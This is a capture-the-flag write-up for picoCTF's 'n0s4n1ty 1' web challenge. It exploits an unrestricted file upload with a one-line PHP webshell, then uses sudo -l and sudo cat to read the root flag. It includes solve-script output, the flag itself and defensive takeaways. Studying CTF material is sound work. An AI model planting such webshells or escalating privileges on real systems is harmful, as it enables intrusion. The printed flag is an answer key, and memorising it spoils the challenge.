# picoCTF — n0s4n1ty 1

| Field      | Detail                        |
|------------|-------------------------------|
| Category   | Web Exploitation              |
| Difficulty | Easy                          |
| Author     | Prince Niyonshuti N.          |
| Tags       | `browser_webshell_solvable`   |
| Flag       | `picoCTF{wh47_c4n_u_d0_wPHP_7189176f}` |

---

## Challenge Description

> A developer has added profile picture upload functionality to a website. However, the implementation is flawed, and it presents an opportunity for you. Your mission, should you choose to accept it, is to navigate to the provided web page and locate the file upload area. Your ultimate goal is to find the hidden flag located in the `/root` directory.

---

## Vulnerability

**Unrestricted File Upload (CWE-434)**

The upload endpoint accepts any file type without validation. Uploaded files are stored in `uploads/` and are directly served by the web server as executable PHP. This allows an attacker to upload a PHP webshell and achieve remote code execution under the web server's process identity.

---

## Solution

### Step 1 — Create the webshell

Create a file named `cmd.php`:

```php
<?php system($_GET['cmd']); ?>
```

### Step 2 — Upload via the profile picture form

Navigate to the web application. Select `cmd.php` as the profile picture and submit. The server responds with:

```
The file cmd.php has been uploaded Path: uploads/cmd.php
```

![Upload Form](screenshots/upload_form.png)

![Upload Success](screenshots/upload_success.png)

### Step 3 — Confirm remote code execution

Access the webshell directly:

```
http://<TARGET>/uploads/cmd.php?cmd=whoami
```

Expected output: `www-data`

### Step 4 — Check sudo privileges

```
http://<TARGET>/uploads/cmd.php?cmd=sudo+-l
```

The server runs with `(ALL) NOPASSWD: ALL`, meaning `www-data` can execute any command as root without a password.

### Step 5 — Read the flag

```
http://<TARGET>/uploads/cmd.php?cmd=sudo+cat+/root/flag.txt
```

![Flag](screenshots/flag.png)

---

## Automated Exploit

The `exploit/solve.py` script performs all steps programmatically.

**Requirements:**

```
pip install requests
```

**Usage:**

```bash
python3 exploit/solve.py http://atlas.picoctf.net:<PORT>
```

**Example output:**

```
[*] Uploading webshell to http://atlas.picoctf.net:PORT/index.php
[+] Upload successful. Path: /uploads/cmd.php
[*] Executing: whoami
[+] whoami: www-data
[*] Executing: sudo -l
[+] sudo -l:
    User www-data may run the following commands on challenge:
        (ALL) NOPASSWD: ALL
[*] Executing: sudo cat /root/flag.txt
[+] FLAG: picoCTF{wh47_c4n_u_d0_wPHP_7189176f}
```

---

## Screenshots

| Screenshot | Description |
|---|---|
| `screenshots/challenge.png` | Challenge description on picoCTF |
| `screenshots/upload_form.png` | Profile picture upload form with `cmd.php` selected |
| `screenshots/upload_success.png` | Server confirms upload at `uploads/cmd.php` |
| `screenshots/flag.png` | Flag retrieved from `/root/flag.txt` |

---

## Repository Structure

```
n0s4n1ty-1/
├── README.md
├── .gitignore
├── exploit/
│   ├── cmd.php          # PHP webshell payload
│   └── solve.py         # Automated exploit script
└── screenshots/
    ├── challenge.png
    ├── upload_form.png
    ├── upload_success.png
    └── flag.png
```

---

## Key Takeaways

- File upload endpoints must validate both the file extension and the MIME type server-side. Client-side checks are trivially bypassed.
- Uploaded files must never be stored in a web-accessible directory if they could be executable. Use a dedicated upload directory outside the web root, or serve files through a controller that sets a forced download header.
- Always check `sudo -l` immediately after gaining a shell. `NOPASSWD: ALL` on a web service account is a critical misconfiguration.

---

*6876h9 — https://github.com/6876h9*
